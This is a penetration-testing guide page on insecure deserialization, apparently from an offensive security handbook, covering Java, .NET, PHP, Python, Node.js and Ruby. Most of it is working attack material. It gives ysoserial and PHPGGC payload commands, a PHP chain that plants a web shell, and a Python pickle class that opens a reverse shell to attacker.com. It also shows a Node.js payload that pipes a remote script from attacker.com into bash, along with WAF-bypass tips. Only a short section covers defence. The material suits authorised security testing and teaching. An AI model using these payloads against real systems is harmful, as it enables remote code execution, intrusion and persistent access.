# Insecure Deserialization

> **OWASP Mapping:** WSTG-INPV-04 — Testing for HTTP Incoming Requests
> **OWASP Top 10:** A08:2021 — Software and Data Integrity Failures
> **CWE:** CWE-502
> **Detection Risk:** Medium
> **Impact Risk:** Critical

---

## Strategic Overview

Insecure deserialization occurs when an application deserializes (reconstructs objects from serialized data) untrusted input without adequate validation. The impact is often remote code execution (RCE) because the deserialization process can trigger arbitrary method calls through carefully constructed object chains known as "gadget chains."

This vulnerability class was A8 in OWASP Top 10 2017 and now falls under A08:2021 (Software and Data Integrity Failures). It affects virtually every language that supports native object serialization: Java, .NET, PHP, Python, Ruby, and Node.js.

The fundamental problem: serialized data encodes not just values but object types and structure. When the application deserializes this data, it instantiates objects and calls methods (constructors, destructors, custom serialization handlers) that can be chained together to perform unintended actions — up to and including arbitrary command execution.

## Technical Deep-Dive

### Identifying Serialized Data

Recognizing serialized formats is the first step. Each language produces distinctive signatures:

| Language | Format Signature | Example |
|----------|-----------------|---------|
| Java | `rO0AB` (Base64) or `AC ED 00 05` (hex) | rO0ABXNyABFqYXZhLnV0... |
| .NET BinaryFormatter | `AAEAAAD/////` (Base64) or `00 01 00 00 00 FF FF FF FF` | AAEAAAD/////AQAAAA... |
| PHP | `O:` (object), `a:` (array), `s:` (string) | O:4:"User":2:{s:4:"name";s:5:"admin"} |
| Python pickle | `\x80\x03` or `\x80\x04` (protocol headers) | gASVKAAAAA... (Base64) |
| Ruby Marshal | `\x04\x08` | BAhvOg... (Base64) |
| Node.js | `{"rce":"_$$ND_FUNC$$_..."}` | JSON with function markers |

**Where to find serialized data:**

- Cookies (especially Java ViewState, .NET ViewState)
- Hidden form fields
- API request/response bodies
- Message queue payloads
- Cache entries
- Session storage

### Java Deserialization

Java deserialization is the most extensively researched attack surface, with numerous known gadget chains.

**Identifying Java serialized objects:**

```
# Base64-encoded Java object starts with rO0AB
# Hex-encoded starts with aced0005
# Look in cookies, POST parameters, custom headers

# Decode and inspect
echo "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==" | base64 -d | xxd | head
```

**ysoserial — the standard Java deserialization exploitation tool:**

```bash
# Generate payload with Commons Collections gadget chain
java -jar ysoserial.jar CommonsCollections1 'ping attacker.com' > payload.bin

# Base64 encode for transmission
java -jar ysoserial.jar CommonsCollections1 'ping attacker.com' | base64 -w0

# Common gadget chains:
# CommonsCollections1-7 (Apache Commons Collections)
# CommonsCollections[x] — requires commons-collections on classpath
# Groovy1 — requires Groovy library
# Spring1/Spring2 — requires Spring framework
# Jdk7u21 — works with JDK 7u21 and below (no library dependency)
# URLDNS — DNS lookup only, useful for detection (no library dependency)

# Detection payload (URLDNS — triggers DNS lookup, no RCE)
java -jar ysoserial.jar URLDNS 'http://xxe-test.burpcollaborator.net' | base64 -w0
```

**Exploitation workflow:**

```
# Step 1: Identify the serialized object location (e.g., cookie)
Cookie: session=rO0ABXNyABFq...

# Step 2: Test with URLDNS payload to confirm deserialization
java -jar ysoserial.jar URLDNS 'http://detect.attacker.com' | base64 -w0
# Replace cookie value with payload, check for DNS callback

# Step 3: Enumerate available gadget chains
# Try each chain with a sleep command or DNS callback
for chain in CommonsCollections1 CommonsCollections2 CommonsCollections3 \
             CommonsCollections4 CommonsCollections5 CommonsCollections6 \
             CommonsCollections7 Groovy1 Spring1 Spring2 Jdk7u21; do
    echo "[*] Testing $chain"
    java -jar ysoserial.jar $chain "ping -c 1 ${chain}.attacker.com" | base64 -w0
    echo ""
done

# Step 4: Execute final payload
java -jar ysoserial.jar CommonsCollections6 'bash -c {echo,BASE64_REVERSE_SHELL}|{base64,-d}|bash' | base64 -w0
```

**Java deserialization in common frameworks:**

```
# Apache Shiro (rememberMe cookie)
# Default encryption key: kPH+bIxk5D2deZiIxcaaaA==
# Decrypt -> Deserialize -> Exploit
# Tool: shiro_attack

# Jenkins (CLI port, before patch)
# Serialized objects sent over CLI protocol

# WebLogic (T3 protocol, IIOP)
# CVE-2015-4852, CVE-2017-10271, CVE-2019-2725

# JBoss (JMXInvokerServlet)
# /invoker/JMXInvokerServlet accepts serialized objects
curl http://target:8080/invoker/JMXInvokerServlet --data-binary @payload.bin
```

### .NET Deserialization

**.NET BinaryFormatter:**

```csharp
// Vulnerable code pattern:
BinaryFormatter formatter = new BinaryFormatter();
object obj = formatter.Deserialize(stream);  // Dangerous!
```

**ysoserial.net — .NET exploitation tool:**

```powershell
# Generate payload
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "ping attacker.com" -o base64

# Common .NET gadget chains:
# TypeConfuseDelegate
# TextFormattingRunProperties
# PSObject (PowerShell)
# WindowsIdentity
# ActivitySurrogateSelector
# ObjectDataProvider (XAML)

# ViewState deserialization (when MAC validation is disabled or key is known)
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c ping attacker.com" --validationalg="SHA1" --validationkey="KEY" --generator="GENERATOR" --viewstateuserkey="USERKEY"
```

**ViewState attacks:**

```
# Identify ViewState in HTML
<input type="hidden" name="__VIEWSTATE" value="..." />

# Check if ViewState is encrypted/signed
# Unprotected ViewState starts with /wEP (base64)
# MAC-protected ViewState can be attacked if the key is known

# Machine key extraction:
# - web.config disclosure (LFI, backup files)
# - Default keys in older frameworks
# - Padding oracle to derive the key (MS10-070)

# Blacklist3r — tool to check ViewState validation
Blacklist3r.exe --viewstate /wEPDw... --generator 1234 --aspnet
```

### PHP Deserialization

**PHP serialized format:**

```
O:4:"User":2:{s:4:"name";s:5:"admin";s:3:"age";i:25;}
# O:4:"User" = Object of class "User" with name length 4
# :2: = 2 properties
# s:4:"name" = string property "name" with length 4
# s:5:"admin" = string value "admin" with length 5
```

**Magic methods exploited in PHP deserialization:**

```php
// __wakeup() — called on unserialize()
// __destruct() — called when object is destroyed
// __toString() — called when object is used as string
// __call() — called when inaccessible method is called

// Vulnerable code:
$user = unserialize($_COOKIE['user']);  // Dangerous!
```

**POP chain (Property-Oriented Programming) exploitation:**

```php
// If the application has a class like:
class FileHandler {
    public $filename;
    public $content;
    public function __destruct() {
        file_put_contents($this->filename, $this->content);
    }
}

// Exploit payload:
$exploit = new FileHandler();
$exploit->filename = '/var/www/html/shell.php';
$exploit->content = '<?php system($_GET["cmd"]); ?>';
echo serialize($exploit);
// O:11:"FileHandler":2:{s:8:"filename";s:28:"/var/www/html/shell.php";s:7:"content";s:29:"<?php system($_GET["cmd"]); ?>";}
```

**PHPGGC — PHP Generic Gadget Chains:**

```bash
# List available gadget chains
phpggc -l

# Generate payload for specific framework
phpggc Laravel/RCE1 system id
phpggc Symfony/RCE4 exec 'id'
phpggc WordPress/RCE1 exec 'id'
phpggc Guzzle/RCE1 system id
phpggc Monolog/RCE1 system id

# Output formats
phpggc -b Laravel/RCE1 system id    # Base64 encoded
phpggc -u Laravel/RCE1 system id    # URL encoded
phpggc -s Laravel/RCE1 system id    # Soft URL encode
```

### Python Pickle Deserialization

**Python pickle exploitation:**

```python
import pickle
import base64
import os

class Exploit(object):
    def __reduce__(self):
        return (os.system, ('id',))

# Generate payload
payload = pickle.dumps(Exploit())
print(base64.b64encode(payload).decode())

# More sophisticated — reverse shell
class ReverseShell(object):
    def __reduce__(self):
        cmd = "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"attacker.com\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'"
        return (os.system, (cmd,))

payload = pickle.dumps(ReverseShell())
print(base64.b64encode(payload).decode())
```

**Where Python pickle is found:**

```
# Flask session cookies (if secret_key is known or weak)
# Redis/Memcached cached objects
# Message queues (Celery tasks)
# Machine learning model files (.pkl)
# Django signed cookies
```

### Node.js Deserialization

**node-serialize vulnerability:**

```javascript
// Vulnerable code:
var serialize = require('node-serialize');
var payload = '{"rce":"_$$ND_FUNC$$_function(){require(\'child_process\').exec(\'id\', function(error, stdout, stderr) { console.log(stdout) });}()"}';
serialize.unserialize(payload);

// IIFE (Immediately Invoked Function Expression) payload:
{"username":"_$$ND_FUNC$$_function(){require('child_process').execSync('curl http://attacker.com/shell.sh | bash')}()"}
```

### Ruby Marshal.load

```ruby
# Vulnerable code:
Marshal.load(user_input)  # Dangerous!

# Exploitation requires finding gadget chains in loaded gems
# Universal Deserialisation Gadget for Ruby 2.x
# ERB template injection through Marshal

# Detection: look for \x04\x08 at start of binary data
```

### ViewState Deserialization (.NET)

```
# Determine ViewState configuration:
# 1. Check if __VIEWSTATE is present in forms
# 2. Decode base64 to check for MAC signature
# 3. Try to identify the generator value

# Check web.config for machineKey:
<machineKey validationKey="..." decryptionKey="..." validation="SHA1" />

# If you have the machine key, generate RCE payload:
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  -c "powershell -e BASE64_PAYLOAD" \
  --path="/vulnerable.aspx" --apppath="/" \
  --decryptionalg="AES" --decryptionkey="DECRYPTION_KEY" \
  --validationalg="SHA1" --validationkey="VALIDATION_KEY"
```

### Burp Suite Methodology

1. **Java Deserialization Scanner extension:** Automatically tests endpoints that receive serialized Java objects. Identifies vulnerable gadget chains.
2. **Repeater for payload testing:** Manually insert ysoserial/PHPGGC payloads into identified deserialization points.
3. **Intruder for chain enumeration:** Fuzz with multiple gadget chain payloads to find which libraries are on the classpath.
4. **Scanner checks:** Burp Scanner detects some deserialization issues, particularly in Java and .NET ViewState.

### Tools Summary

| Tool | Language | Purpose |
|------|----------|---------|
| ysoserial | Java | Gadget chain payload generation |
| ysoserial.net | .NET | .NET gadget chain payloads |
| PHPGGC | PHP | PHP framework gadget chains |
| marshalsec | Java | Additional Java gadget chains |
| Blacklist3r | .NET | ViewState key analysis |
| Java Deserialization Scanner | Java (Burp) | Automated detection |
| Freddy (Burp extension) | Multi | Detects multiple formats |

## Detection & Mitigation Awareness

**Defensive measures you may encounter:**

- Type allowlisting during deserialization (Java: ObjectInputFilter)
- Integrity checks on serialized data (HMAC signatures)
- Using safe alternatives: JSON instead of native serialization
- Language-specific protections: PHP 7's `allowed_classes` parameter for `unserialize()`
- WAF signatures for known gadget chain patterns

**Detection indicators:**

- Deserialization exceptions in application logs
- Unusual process execution from web application process
- Known serialization format signatures in HTTP traffic
- Network connections from the application server following deserialization

**Bypass considerations:**

- Signed/encrypted serialized data requires key extraction
- Type filtering can sometimes be bypassed with nested objects
- WAF evasion through encoding layers (Base64, gzip, then Base64)
- Alternative serialization formats not covered by filters

## Cross-References

- [Encoding Bypass](../13-waf-and-filter-evasion/encoding-bypass.md) — encoding techniques to bypass WAF detection of serialized payloads
- [File Inclusion](file-inclusion.md) — LFI can be used to read source code and identify gadget classes

## References

- OWASP Testing Guide: WSTG-INPV-04
- OWASP Deserialization Cheat Sheet
- PortSwigger Web Security Academy: Insecure Deserialization
- ysoserial: https://github.com/frohoff/ysoserial
- ysoserial.net: https://github.com/pwntester/ysoserial.net
- PHPGGC: https://github.com/ambionics/phpggc
- "Marshalling Pickles" — AppSecCali 2015 (Chris Frohoff, Gabriel Lawrence)
- "Friday the 13th: JSON Attacks" — BlackHat USA 2017
